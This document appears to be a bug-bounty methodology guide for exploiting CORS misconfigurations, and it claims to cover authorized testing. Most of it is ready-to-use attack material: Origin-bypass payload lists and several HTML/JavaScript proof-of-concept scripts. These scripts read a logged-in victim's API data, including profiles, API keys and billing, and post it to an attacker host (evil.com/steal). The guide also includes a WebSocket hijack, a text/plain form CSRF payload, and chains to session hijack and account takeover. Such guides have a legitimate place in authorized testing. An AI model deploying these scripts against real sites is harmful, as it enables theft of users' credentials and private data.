# CORS Misconfiguration — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Reflected Origin** — Server reflects arbitrary Origin in Access-Control-Allow-Origin
2. **Null Origin** — Server allows `Origin: null`
3. **Subdomain Wildcard** — Trusts all subdomains (*.target.com) including XSS-vulnerable ones
4. **Prefix/Suffix Match** — Trusts origins matching partial domain (target.com.evil.com)
5. **Pre-flight Bypass** — Simple requests (GET/POST with specific content-types) skip pre-flight
6. **Credentials Included** — `Access-Control-Allow-Credentials: true` with weak origin check
7. **Internal Network CORS** — CORS allowing access from internal IPs/hosts
8. **Vary Header Missing** — No `Vary: Origin` causing cache poisoning

## Testing Methodology

### Step 1: Probe Origin Reflection
```
# Send request with custom Origin header:
Origin: https://evil.com
# Check response for:
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true

# If origin is reflected → exploitable
```

### Step 2: Test Origin Variations
```
# Arbitrary origin
Origin: https://evil.com

# Null origin
Origin: null

# Subdomain
Origin: https://evil.target.com

# Target as subdomain of attacker
Origin: https://target.com.evil.com

# Prefix match
Origin: https://target.com.evil.com
Origin: https://target.comevil.com

# Suffix match
Origin: https://eviltarget.com

# With underscore
Origin: https://target_com.evil.com

# Protocol downgrade
Origin: http://target.com

# Port variation
Origin: https://target.com:8443

# Special characters
Origin: https://target.com%60.evil.com
Origin: https://target.com}.evil.com
```

### Step 3: Exploit CORS Misconfiguration

**Steal sensitive data (reflected origin + credentials):**
```html
<script>
var req = new XMLHttpRequest();
req.onload = function() {
  // Send stolen data to attacker
  fetch('https://evil.com/steal', {
    method: 'POST',
    body: this.responseText
  });
};
req.open('GET', 'https://target.com/api/user/profile', true);
req.withCredentials = true;
req.send();
</script>
```

**Null origin exploit (via sandboxed iframe):**
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  srcdoc="
  <script>
    var req = new XMLHttpRequest();
    req.onload = function() {
      fetch('https://evil.com/steal', {
        method: 'POST',
        body: this.responseText
      });
    };
    req.open('GET', 'https://target.com/api/sensitive', true);
    req.withCredentials = true;
    req.send();
  </script>">
</iframe>
```

**Subdomain trust exploit:**
```
# 1. Find XSS on any subdomain of target.com
# 2. Use XSS to make cross-origin request to main target
# 3. CORS trusts *.target.com → data accessible
```

### Step 4: Advanced CORS Attacks

**CORS + cache poisoning:**
```
# If server reflects Origin but no Vary: Origin header:
# 1. Send request with Origin: https://evil.com
# 2. Response cached with ACAO: https://evil.com
# 3. All subsequent users get the cached CORS headers
# 4. Evil.com can now read responses for all users
```

**WebSocket origin bypass:**
```javascript
// WebSocket doesn't enforce same-origin policy
// If server doesn't validate Origin header:
var ws = new WebSocket('wss://target.com/ws');
ws.onmessage = function(e) {
  fetch('https://evil.com/steal', {
    method: 'POST',
    body: e.data
  });
};
```

**Pre-flight bypass for simple requests:**
```
# These don't trigger pre-flight:
# - GET, HEAD, POST methods
# - Content-Type: application/x-www-form-urlencoded, multipart/form-data, text/plain
# - No custom headers

# If API accepts text/plain:
<form action="https://target.com/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"evil@attacker.com","x":"' value='"}'>
</form>
```

### Step 5: Impact Assessment

**Data theft targets:**
- User profile data (email, phone, address)
- API keys and tokens
- Financial information
- Private messages
- Admin-level data
- Internal API responses

**Chain: CORS → Account Takeover:**
1. CORS to steal CSRF token from API
2. Use token to change email/password
3. Full account takeover

**Chain: CORS → Session Hijack:**
1. CORS to steal session token from `/api/session`
2. Use stolen token to impersonate user

### Step 6: Regex Bypass Techniques

**Suffix matching bypass:**
```
# If server checks: origin.endsWith("target.com")
Origin: https://eviltarget.com
Origin: https://nottarget.com
```

**Prefix matching bypass:**
```
# If server checks: origin.startsWith("https://target.com")
Origin: https://target.com.evil.com
Origin: https://target.com-evil.com
```

**Dot-as-wildcard regex bug:**
```
# If regex is: /target.com$/  (unescaped dot)
Origin: https://targetXcom.evil.com
```

**Underscore in subdomain:**
```
# Some browsers accept underscores, some don't
Origin: https://evil_target.com
# May bypass validation while still being valid in browser
```

**Special character injection:**
```
Origin: https://target.com`.evil.com
Origin: https://target.com}.evil.com
Origin: https://target.com{.evil.com
Origin: https://target.com!.evil.com
Origin: https://target.com&.evil.com
```

### Step 7: Internal Network CORS

```
# CORS that trusts internal origins
# From compromised internal host or via XSS on internal app:
Origin: https://internal.corp.target.com
Origin: http://192.168.1.100

# Access sensitive internal APIs from external:
# 1. Find XSS on any internal-facing page (even low-sev)
# 2. Use XSS to make credentialed CORS request to internal API
# 3. Internal API trusts internal origin → data leaked
```

### Step 8: Exploiting CORS in APIs

**GraphQL CORS abuse:**
```javascript
// GraphQL endpoint with CORS misconfiguration
var req = new XMLHttpRequest();
req.onload = function() {
  fetch('https://evil.com/steal', {method: 'POST', body: this.responseText});
};
req.open('POST', 'https://target.com/graphql', true);
req.withCredentials = true;
req.setRequestHeader('Content-Type', 'text/plain');
req.send('{"query":"{ viewer { email apiKey } }"}');
```

**REST API data extraction:**
```html
<script>
// Loop through API endpoints to extract data
const endpoints = ['/api/user', '/api/settings', '/api/billing', '/api/keys'];
endpoints.forEach(ep => {
  fetch('https://target.com' + ep, {credentials: 'include'})
    .then(r => r.text())
    .then(data => {
      navigator.sendBeacon('https://evil.com/steal', ep + ':' + data);
    });
});
</script>
```

## Bounty Optimization

**Critical:**
- CORS + credentials allowing extraction of API keys, tokens, PII
- CORS enabling full account takeover via session/CSRF token theft
- Internal network CORS exploitation from external

**High:**
- Reflected origin with credentials on sensitive endpoints
- Null origin accepted with credentials
- Subdomain trust with known XSS on subdomain

**Medium:**
- CORS misconfiguration on non-sensitive endpoints
- Reflected origin without credentials

**Low/Informative:**
- CORS misconfiguration but no Access-Control-Allow-Credentials
- Wildcard origin (*) — cannot send credentials anyway
- Pre-flight correctly blocks custom headers

## Common Pitfalls
- Wildcard (*) ACAO never allows credentials — not exploitable for auth'd data
- Pre-flight checks may block exploitation even with misconfigured simple-request CORS
- Some CDN-cached responses have ACAO headers that look misconfigured but are intentional
- Testing with curl/Burp doesn't prove browser exploitability — always verify with actual HTML PoC

## References
- 48 CORS writeups catalogued from bug bounty reports
- CORS misconfiguration leading to account takeover patterns
- Cache poisoning via missing Vary: Origin
- Null origin bypass via sandboxed iframes
- Pre-flight bypass via simple request content-types
